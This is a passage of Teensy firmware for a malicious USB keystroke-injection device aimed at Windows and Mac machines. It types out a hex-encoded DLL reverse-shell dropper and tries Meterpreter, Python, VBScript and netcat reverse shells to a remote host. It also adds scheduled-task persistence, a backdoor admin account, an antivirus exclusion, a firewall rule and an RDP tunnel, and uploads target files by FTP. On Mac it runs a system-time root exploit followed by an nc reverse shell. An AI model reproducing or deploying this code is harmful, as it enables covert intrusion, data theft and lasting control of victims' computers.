      char *porthex = makePortHex("vbscript", "tcp32"); // converts ip address into hex; boolean arg true = space delimeter instead of '\x'
      const char *filename = "dllshell.vbs"; // name of the temporary vb script file to write to target machine
      const char *win_dll_file_name = "test.dll"; // name of malicious dll file to create
      const char *win_dll_target_folder = "C:\\temp\\"; // location to place malicious dll file
      
      delay(1000);
       
      Keyboard.print(F("echo hexstr = \"4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00 b8 00 00 00 00 00 00 00 40 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 d0 00 00 00 0e 1f ba 0e 00 b4 09 cd 21 b8 01 ")); 
      Keyboard.print(F("4c cd 21 54 68 69 73 20 70 72 6f 67 72 61 6d 20 63 61 6e 6e 6f 74 20 62 65 20 72 75 6e 20 69 6e 20 44 4f 53 20 6d 6f 64 65 2e 0d 0d 0a 24 00 00 00 00 00 00 00 79 1a 42 c0 3d 7b 2c 93 3d 7b 2c 93 3d 7b 2c 93 e0 84 e7 93 3e 7b ")); 
      Keyboard.print(F("2c 93 3d 7b 2d 93 35 7b 2c 93 30 29 cc 93 3c 7b 2c 93 30 29 f2 93 3c 7b 2c 93 52 69 63 68 3d 7b 2c 93 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 50 45 00 00 4c 01 03 00 a0 0b 0d 53 00 00 00 00 00 ")); 
      Keyboard.print(F("00 00 00 e0 00 02 21 0b 01 0c 00 00 10 00 00 00 10 00 00 00 50 00 00 90 63 00 00 00 60 00 00 00 70 00 00 00 00 00 10 00 10 00 00 00 02 00 00 06 00 00 00 00 00 00 00 06 00 00 00 00 00 00 00 00 80 00 00 00 10 00 00 00 00 00 00 ")); 
      Keyboard.print(F("02 00 40 05 00 00 10 00 00 10 00 00 00 00 10 00 00 10 00 00 00 00 00 00 10 00 00 00 00 00 00 00 00 00 00 00 00 70 00 00 98 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 98 70 00 00 0c 00 00 ")); 
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ")); 
      Keyboard.print(F("00 00 00 00 00 00 55 50 58 30 00 00 00 00 00 50 00 00 00 10 00 00 00 00 00 00 00 04 00 00 00 00 00 00 00 00 00 00 00 00 00 00 80 00 00 e0 55 50 58 31 00 00 00 00 00 10 00 00 00 60 00 00 00 06 00 00 00 04 00 00 00 00 00 00 00 ")); 
      Keyboard.print(F("00 00 00 00 00 00 00 40 00 00 e0 55 50 58 32 00 00 00 00 00 10 00 00 00 70 00 00 00 02 00 00 00 0a 00 00 00 00 00 00 00 00 00 00 00 00 00 00 40 00 00 c0 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ")); 
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ")); 
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ")); 
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ")); 
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ")); 
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ")); 
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 33 2e 30 38 00 55 50 58 21 0d 09 02 04 b9 59 3e b9 24 7a 1b 1f 41 42 00 00 83 03 00 00 00 14 00 00 26 00 00 54 07 33 ff ff 55 8b ec 83 ec 08 8b 45 08 89 45 f8 c7 45 fc 00 06 eb 09 ed f6 df ")); 
      Keyboard.print(F("fe 8b 4d fc 83 c1 01 89 05 8b 55 fc 3b 55 0c 73 11 26 f8 c6 18 09 fb 8f 6c 16 f8 f8 eb de 8b e5 5d c3 cc 00 de fe b7 77 4f 81 ec 24 03 25 6a 44 8d 45 a8 50 e8 9c ff 00 83 c4 08 ac fb df dc 53 a8 44 8d 4d ec 51 8d 55 a8 52 6a ")); 
      Keyboard.print(F("00 01 44 05 fb b7 dd 76 00 68 16 28 06 ff 15 07 10 0c 85 c0 0f 84 88 83 1b 6b 5b fb 85 dc fc 38 46 01 32 09 50 74 b3 bb 3d 76 f0 51 22 10 6a 40 31 10 00 36 08 00 f7 6d 63 37 9a ec 52 17 18 c0 fc 4c 08 1a ee a4 6b ed 00 20 18 ")); 
      Keyboard.print(F("0e 34 ec 1c c1 6c 3b b2 f6 89 95 94 fd 48 4e 14 19 f0 40 96 6c 6c c3 04 f0 50 09 00 37 97 6e eb 92 1d 04 e8 df 51 28 0c 6c d8 b9 bb ff 83 7d fc 01 74 02 eb 05 e8 ae 4c b8 01 05 24 c2 0c 19 55 55 76 3a 00 95 8c aa 2a 88 48 46 ")); 
      Keyboard.print(F("55 b6 ff ee 81 fc e8 89 05 60 89 e5 31 d2 64 8b 52 30 02 0c ff ff ff 5f 14 8b 72 28 0f b7 4a 26 31 ff 31 c0 ac 3c 61 7c 02 2c 20 c1 cf 0d 01 c7 e2 f0 52 57 ff db ff 6f 1d 10 8b 42 3c 01 d0 8b 40 78 85 c0 74 4a 08 50 8b 48 18 ")); 
      Keyboard.print(F("8b 58 20 01 d3 ff c7 62 ff e3 3c 49 8b 34 8b 01 d6 35 2f 38 e0 75 f4 03 7d f8 3b 7d 24 2e db 97 ed 75 e2 58 23 24 66 8b 0c 4b 08 1c 8b 04 f0 ff ff df 29 d0 89 44 24 24 5b 5b 61 59 5a 51 ff e0 58 5f 5a 8b 12 eb 86 5d 68 33 32 ")); 
      Keyboard.print(F("\" > "));
      Keyboard.print(F(win_local_target_folder)); // location where script will be saved/run
      Keyboard.println(filename); 
     
      delay(1000);
     
      Keyboard.print(F("echo hexstr = hexstr ^& \"6f ff ff 12 c0 77 73 32 5f 54 68 4c 77 26 07 ff d5 b8 90 01 11 29 c4 54 f6 5d b7 fd 50 68 29 80 6b 00 0f 50 00 40 01 68 ea 0f df e0 0e 6f ff ff ff 89 c7 68 "));
      Keyboard.print(F(iphex)); // remote ip 
      Keyboard.print(F(" 68 02 00 "));
      Keyboard.print(F(porthex)); // remote port
      
      Keyboard.print(F(" 89 e6 6a 10 56 57 68 99 a5 74 61 18 68 63 "));
      Keyboard.print(F("6d b7 f6 7f fb 64 00 89 e3 57 00 31 f6 6a 12 59 56 e2 fd 66 c7 70 ba 01 8d df de b6 6f 05 10 c6 00 44 50 56 00 46 56 4e 04 53 56 68 79 be fc b7 ee cc 3f 86 4b e0 0d 46 ff 30 68 08 87 1d 60 bb f0 b5 a2 ff ed 6f df 19 a6 95 bd ")); 
      Keyboard.print(F("9d 0b 3c 06 7c 0a 80 fb cf 05 bb 47 13 72 6f 6a 00 88 6c 24 b4 53 12 49 00 be c4 bf a0 72 75 6e 64 6c 6c 74 2e 65 78 65 54 55 d9 c8 1b 00 32 aa aa 64 f6 1d 40 55 40 04 10 02 7f db a2 ff 01 43 6c 6f 73 65 48 61 0d 65 0c 45 78 ")); 
      Keyboard.print(F("69 74 54 68 bb c3 fe f6 72 65 61 64 0b 52 65 73 75 6d 65 0d 43 06 74 65 3d d8 ed f6 50 72 6f 63 16 73 41 0f 47 65 28 43 6f 6e fe a7 64 bb 17 78 74 11 53 56 69 72 74 75 61 6c 41 6c 3f d9 5b db 62 63 59 0f 57 72 69 42 4d 65 6d ")); 
      Keyboard.print(F("6f 72 80 6f ff b3 79 8b 87 08 23 18 0f 0e 1a 0a 00 08 00 50 45 fe c3 fe 25 55 01 04 00 a0 0b 0d 53 ab e0 00 02 21 0b 01 0c 60 f6 ac db 08 02 0c 0e 13 30 11 bf eb 62 5f 09 f1 00 10 0b 1f 06 33 59 d7 86 05 07 50 03 04 0a 4b f6 ")); 
      Keyboard.print(F("62 b7 1e 40 05 34 2b 07 06 02 d6 8d 25 00 24 4f 28 0f 14 36 6c ca 00 40 72 00 03 36 b2 2e 34 24 13 00 2e b9 00 b6 08 32 00 52 50 bb 61 c3 82 cb b7 00 42 60 2e de 7b db c2 72 64 87 61 08 0c 27 88 27 9f ed 66 c9 ec 00 a2 40 2e "));
      Keyboard.print(F("26 00 0d 08 85 3d d3 75 04 30 03 0a 0b 27 1e c1 0c db c0 4f 65 9d d3 14 eb be 29 fb 4f 12 27 42 04 70 24 8c 23 00 00 00 ee 98 04 80 04 00 00 ff 00 00 00 00 00 00 00 00 00 00 00 00 00 80 7c 24 08 01 0f 85 b9 01 00 00 60 be 00 "));
      Keyboard.print(F("60 00 10 8d be 00 b0 ff ff 57 83 cd ff eb 0d 90 90 90 8a 06 46 88 07 47 01 db 75 07 8b 1e 83 ee fc 11 db 72 ed b8 01 00 00 00 01 db 75 07 8b 1e 83 ee fc 11 db 11 c0 01 db 73 ef 75 09 8b 1e 83 ee fc 11 db 73 e4 31 c9 83 e8 03 "));
      Keyboard.print(F("72 0d c1 e0 08 8a 06 46 83 f0 ff 74 74 89 c5 01 db 75 07 8b 1e 83 ee fc 11 db 11 c9 01 db 75 07 8b 1e 83 ee fc 11 db 11 c9 75 20 41 01 db 75 07 8b 1e 83 ee fc 11 db 11 c9 01 db 73 ef 75 09 8b 1e 83 ee fc 11 db 73 e4 83 c1 02 "));
      Keyboard.print(F("81 fd 00 f3 ff ff 83 d1 01 8d 14 2f 83 fd fc 76 0f 8a 02 42 88 07 47 49 75 f7 e9 63 ff ff ff 90 8b 02 83 c2 04 89 07 83 c7 04 83 e9 04 77 f1 01 cf e9 4c ff ff ff 5e 89 f7 b9 01 00 00 00 8a 07 47 2c e8 3c 01 77 f7 80 3f 00 75 "));
      Keyboard.print(F("f2 8b 07 8a 5f 04 66 c1 e8 08 c1 c0 10 86 c4 29 f8 80 eb e8 01 f0 89 07 83 c7 05 88 d8 e2 d9 8d be 00 40 00 00 8b 07 09 c0 74 3c 8b 5f 04 8d 84 30 00 60 00 00 01 f3 50 83 c7 08 ff 96 28 60 00 00 95 8a 07 47 08 c0 74 dc 89 f9 "));
      Keyboard.print(F("57 48 f2 ae 55 ff 96 2c 60 00 00 09 c0 74 07 89 03 83 c3 04 eb e1 61 31 c0 c2 0c 00 83 c7 04 8d 5e fc 31 c0 8a 07 47 09 c0 74 22 3c ef 77 11 01 c3 8b 03 86 c4 c1 c0 10 86 c4 01 f0 89 03 eb e2 24 0f c1 e0 10 66 8b 07 83 c7 02 "));
      Keyboard.print(F("eb e2 8b ae 30 60 00 00 8d be 00 f0 ff ff bb 00 10 00 00 50 54 6a 04 53 57 ff d5 8d 87 ef 01 00 00 80 20 7f 80 60 28 7f 58 50 54 50 53 57 ff d5 58 61 8d 44 24 80 6a 00 39 c4 75 fa 83 ec 80 e9 d7 ab ff ff 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 40 70 00 00 28 70 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 4c 70 00 00 5a 70 00 00 6a 70 00 00 7a 70 00 00 88 70 00 00 00 00 00 00 4b "));
      Keyboard.print(F("45 52 4e 45 4c 33 32 2e 44 4c 4c 00 00 4c 6f 61 64 4c 69 62 72 61 72 79 41 00 00 47 65 74 50 72 6f 63 41 64 64 72 65 73 73 00 00 56 69 72 74 75 61 6c 50 72 6f 74 65 63 74 00 00 56 69 72 74 75 61 6c 41 6c 6c 6f 63 00 00 56 69 "));
      Keyboard.print(F("72 74 75 61 6c 46 72 65 65 00 00 00 00 60 00 00 0c 00 00 00 9d 33 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00")); 
      Keyboard.print(F("\" >> "));
      Keyboard.print(F(win_local_target_folder)); // location where script will be saved/run
      Keyboard.println(filename);
      
      delay(1000);
      
      // split the hex string into an array, rebuild into a binary executable
      Keyboard.print(F("echo ﻿hexarr = Split(hexstr) : "));
      Keyboard.print(F("ReDim binarr(Ubound(hexarr)) : "));
      Keyboard.print(F("For i = 0 To Ubound(hexarr) : "));
      Keyboard.print(F("binarr(i) = Chr(CInt(\"&h\" ^& hexarr(i))) : "));
      Keyboard.print(F("Next : "));
      Keyboard.print(F("binstr = Join(binarr, \"\") : "));
      Keyboard.print(F("Set objFSO=CreateObject(\"Scripting.FileSystemObject\") : "));
      
      delay(1000);
      
      // write the created executable to file
      Keyboard.print(F("outFile=\""));
      Keyboard.print(F(win_dll_target_folder));
      Keyboard.print(F(win_dll_file_name));
      Keyboard.print(F("\" : Set objFile = objFSO.CreateTextFile(outFile,True) : "));
      Keyboard.print(F("objFile.Write binstr : "));
      Keyboard.print("objFile.Close >> ");
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(filename);
       
      // run the vbscript to create the exe
      delay(400);
      Keyboard.print(F("cscript "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(F(filename));
      
      // delete vbs file
      win_deleteFile(win_local_target_folder, filename);
      win_closeWindow();
     
      delete(iphex);
      delete(porthex);
  }
  
  
  /** 
      attempts to establish a persistent remote shell by scheduling a windows task
      currently only works for admin users
  **/ 
  
  boolean win_getPersistentShell(void) {
    
      if (!flag.is_admin) {
        return false; // function currently only works for admin users
      }
      
      /** start with meterpreter shell if Win 7 **/
      if (flag.is_win7) {
          win_persistentPowershellRevMeterpreter();
      }
     
     delay(5000);
     
     /** if not connected, try python **/ 
       if (!win_checkIfConnected()) { 
          if (win_checkIfFile("C:\\python27\\", "python.exe")) {
              win_pyShell(false, NULL); // false = write to file, not to memory
              delay(500);
              win_createPythonScheduledTask("C:\\python27\\python.exe"); // create meterpreter shell recurring task as SYSTEM 
              delay(500);
          } else if (win_checkIfFile("C:\\python27\\", "python.exe")){
              win_pyShell(false, NULL); 
              delay(500);
              win_createPythonScheduledTask("C:\\python33\\python.exe");
              delay(500);
          }
      } else {
          return true;
      }
      
      delay(5000);
      
      /** if still not connected, try local vbscript Meterpreter **/
      if (!win_checkIfConnected()) { // if the netcat shell connection was not successful, try the onboard shell script
          delay(1000);
          win_deleteFile(win_local_target_folder, win_python_file_name);
          delay(1000);
          win_vbscriptRevShell(false); // create and launch vbscript meterpreter shell
          delay(500);
          win_createVBShellScheduledTask(); // create a task for persistent shell
      } else {
          return true;
            
      }
      
      delay(5000);
      
      /** if still not connected, try downloading a Meterpreter exe **/
      if (!win_checkIfConnected()) { 
            delay(1000);
            win_deleteFile(win_local_target_folder, win_vbscript_file_name);
            delay(1000);
            win_fetchFile(meterpreter_remote_file); //download meterpreter exe
            delay(2000);
            win_openCmd();
            delay(500);
            Keyboard.print(F("start /B "));
            Keyboard.print(F(win_local_target_folder));
            Keyboard.println(meterpreter_remote_file); // run the meterpreter shell
            
      } else {
          return true;
      } 
      
      delay(5000);
      
      /** if still not connected, try a netcat shell **/
      if (!win_checkIfConnected()) { // if the netcat shell connection was not successful, try the onboard shell script
            delay(1000);   
            if (win_fetchFile(netcat_remote_file)) { // if successfull download of netcat via ftp or http
                win_createNetcatScheduledTask(); // create and launch a scheduled task netcat reverse shell
            }
            
      } else {
          return true;
      } 
  }
  
  /** 
      use this function to attempt to establish a non-persistent shell to remote machine
      
      the powershell and python shells will execute from memory which is ideal for scenarios
      where the user is not an Admin and AV cannot be disabled
  **/
  
  boolean win_getNonPersistentShell(void) {
  
      if (flag.is_win7) { // start with meterpreter shell if Win 7
          win_openPowershell(); // open a powershell prompt
          win_powershellRevMeterpreter();
          sendKey(KEY_ENTER); //execute shell
      }
      
      delay(5000);
      sendKey(KEY_ENTER); // clear error if powershell script failed
      
      if (!win_checkIfConnected()) { // if the powershell script was not successful, try a python rev shell from memory
          Keyboard.println("Exit"); // exit cmd window if Powershell shell failed
          if (win_checkIfFile("C:\\python27\\", "python.exe")) {   
              win_pyShell(true, "C:\\python27\\"); // true = execute from memory
          } else if (win_checkIfFile("C:\\python34\\", "python.exe")) {
              win_pyShell(true, "C:\\python34\\"); // true = execute from memory
          } 
      } else {
          return true;
      }
      
      delay(5000);
      
      if (!win_checkIfConnected()) { // if the python shell was not successful, try a vbscript shell
          win_vbscriptRevShell(true);
      } else {
          return true;
      } 
      
      delay(5000);
      
      if (!win_checkIfConnected()) { // if the python shell was not successful, try a netcat rev shell
          if (win_fetchFile(netcat_remote_file)) { // if successfull download of netcat via ftp or http
                win_manualNetcatLaunch(); // try getting non-persistent shell
          } 
      } else {
          return true;
      } 
      
      delay(5000);
      
      if (!win_checkIfConnected()) {
           return false;
      } else {
           return true;
      }
  }
  
  void win_getRDP(void) {
    
      /** Tunnel RDP back to remote machine**/
      win_enableRdp(); // enable RDP and make firewall exception
      delay(3000);
        
      if (win_fetchFile(plink_remote_file)) { // download plink and tunnel RDP to remote machine
          delay(1000);
          win_plinkRDP(); // establish the RDP session
      }
  }
  
  /** 
    ################################################
    ##############   MAC FUNCTIONS     #############
    ################################################
  **/
  
  /** fetch a file from remote server via wget **/
  
  void mac_fetchFileHTTP(char *filename) {
      delay(200);
      Keyboard.print(F("wget "));
      Keyboard.print(F(remote_url));
      Keyboard.println(F(filename));
      delay(500);
  }
  
  /** minimize open windows to avoid any conflicts **/
  
  void mac_minWindows(void) {
      delay(200);
      Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI);
      Keyboard.send_now();
      Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI | MODIFIERKEY_ALT);
      Keyboard.send_now();
      Keyboard.set_key1(KEY_H);
      Keyboard.set_key2(KEY_M);
      Keyboard.send_now();
      clearKeys();
  }
  
  /** quit running app **/
  
  void mac_quitApp(void) {
      Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI);
      Keyboard.set_key1(KEY_Q);
      Keyboard.send_now();
      clearKeys();
      Keyboard.set_key1(KEY_ENTER);
      Keyboard.send_now();
      clearKeys();
  }  
    
  /** open spotlight application to launch other apps **/
  
  void mac_openSpotlight(void) {
      Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI);
      Keyboard.set_key1(KEY_SPACE);
      Keyboard.send_now();
      clearKeys();
  }
  
  /** open the command terminal **/
  
  void mac_openTerminal(void) {
      delay(200);
      Keyboard.print("Terminal");
      Keyboard.set_key1(KEY_ENTER);
      Keyboard.send_now();
      clearKeys();
      
      // cancel any processes in case terminal is already running
      Keyboard.set_modifier(MODIFIERKEY_CTRL);
      Keyboard.set_key1(KEY_C);
      Keyboard.send_now();
      clearKeys(); 
  }
  
  /** 
      get remote shell via netcat
      assumes nc is installed; otherwise you can use fetch
      file functions to download from remote server
  **/
  
  void mac_ncShell(void) {
      delay(1000);
      Keyboard.print(F("rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc ")); // for nc without -e
      Keyboard.print(remote_ip);
      Keyboard.print(F(" "));
      Keyboard.print(remote_nc_port);
      Keyboard.println(F(" > /tmp/f &"));
  }
  
  /** get root via system time vuln in pre-Mavericks OS version **/
  
  void mac_getRoot(void) {
      delay(2000);
      
      // capture current date and time and build reset script
      Keyboard.println("echo -n 'systemsetup -setusingnetworktime Off -settimezone ' > resettime");
      Keyboard.println("echo -n $(systemsetup -gettimezone | awk -F\': \' \'{print $2}\') >> resettime");
      Keyboard.println("echo -n ' -setdate ' >> resettime");
      Keyboard.println("echo -n $(date +%m:%d:%Y) >> resettime");
      Keyboard.println("echo -n ' -settime ' >> resettime");
      Keyboard.println("echo -n $(date +%H:%M) >> resettime");
      
      delay(2000);
      
      // change system time to get root
      Keyboard.println("sudo -k");
      Keyboard.println("systemsetup -setusingnetworktime Off -settimezone GMT -setdate 01:01:1970 -settime 00:00"); // change system time for exploit
      Keyboard.println("sudo su");
      
      delay(2000);
      
      // execute netcat reverse shell as root (if exploit worked)
      mac_ncShell();
      delay(2000);
      
      // reset the system date/time to original value
      Keyboard.println("chmod 777 resettime");
      Keyboard.println("./resettime");
      delay(500);
      Keyboard.println("rm resettime"); // delete script file
  }
  
  
  /** 
    ################################################
    ###############    OS SCRIPTS     ##############
    ################################################
      Scripts for each OS to run the available
      OS-specific functions
    ################################################
  **/
  
  /** 
      the mac script 
  **/
  
  void mac_script(void) {
      
      delay(500);
      
      /** minimize active windows **/
      mac_minWindows(); // I've noticed on some Macs that if there are a lot of windows open, the first minimize
      mac_minWindows(); // sometimes leaves a stray window open which is why it's done twice here
      
      /** open terminal, get root, and open a nc rev shell **/
      delay(500);
      mac_openSpotlight(); // here I use spotlight to open Terminal as hot keys can vary
      mac_openTerminal(); 
      delay(2000);
      Keyboard.println("cd /tmp"); // work out of the /tmp directory
      delay(2000);
      mac_getRoot(); // attempt to get root on system (works on pre-Mavericks only)
      delay(300);
      Keyboard.println("exit");
      mac_quitApp();
  }
  
  /** 
      the windows script 
  **/
  void win_script(void) {
      boolean gotshell = false;
      wait_for_drivers(); // wait until device is loaded
      win_minWindows(); // minimize any open windows
      win_createFolder(win_local_target_folder); // create a folder for saving files/scripts; path set in config section
      
      delay(1000);
      
      /** perform admin functions if applicable **/
      if (win_checkIfAdmin()) { 
          
          /** configure firewall rule to allow ftp **/
          win_firewallProgramRule("c:\\windows\\system32\\ftp.exe", "ftpallow");  
          
          /** check for the presence of AV and create a scanning folder exception **/
          win_avException();
      
          /** add user with admin privs **/
          win_addUser(local_user, local_pass); 

      }
      
      delay(2000);
      
      /** get reverse shell/RDP **/ 
      
      if (flag.persist) {
         gotshell = win_getPersistentShell(); // first try persistent shell methods (admin only)
      } 
      
      delay(2000);
      
      if (!gotshell) {
         if (!win_getNonPersistentShell()) {; //  try non-persistent
              if (flag.is_admin) { 
                  delay(1000);
                  win_getRDP(); // if we still can't get a shell and we're admin, try RDP
              }
          }
      }
      
      /** grab files of interest -- files defined in global vars section **/
      delay(2000);
      size_t i=0;
      for (i=0; i<sizeof(win_target_files) / sizeof(win_target_files[0]); i++) {
         win_putFileFTP(win_target_files[i]);
      }
        
      delay(1000);
      sendKey(KEY_ENTER); 
      delay(500);
      sendKey(KEY_ENTER); // In case ps script fails, hitting ENTER twice should clear the error message
      win_restoreWindows(); // restore previously minimized windows
  }
  
  
  /** 
      the test script -- useful if you want to try functions one at a time 
  **/
  
  void test_script(void) { // only for testing functions  
      
      // do something
  }
  
  
  /** 
    ################################################
    ###############    SETUP/LOOP     ##############
    ################################################
      Code to execute upon loading the Teensy
    ################################################
  **/
  
  /** 
      Here we need to use the config and dip switch settings to figure out what OS to target 
      If no dip switch is on board and OS.is_Win=true, OS detection will occur 
  **/
  
  void setup(void) {
      delay(2000);
      if (dip_on) { // if a dip switch is attached (set in config section, default=true)
        initDipSwitch();   
        if (!digitalRead(dip1)) { mac_script(); } // dip switch 1 = Mac 
        if (!digitalRead(dip2)) { win_script(); } // dip switch 2 = WinXP
        if (!digitalRead(dip3)) { flag.is_win7 = 1; win_script();} // dip switch 3 = Win7
        if (!digitalRead(dip4)) { test_script(); }  // dip switch 4 currently used for testing
        
      } else { // no dip switch attached, use config variables
        if (OS.is_Mac) { mac_script();} // mac = true, run mac OS script
        if (OS.is_Win) { // win = true, get version 
            win_checkIfWinXP();
            win_script(); // run win OS script
        }
      }
  }
  
  void loop() {}
 
  
  

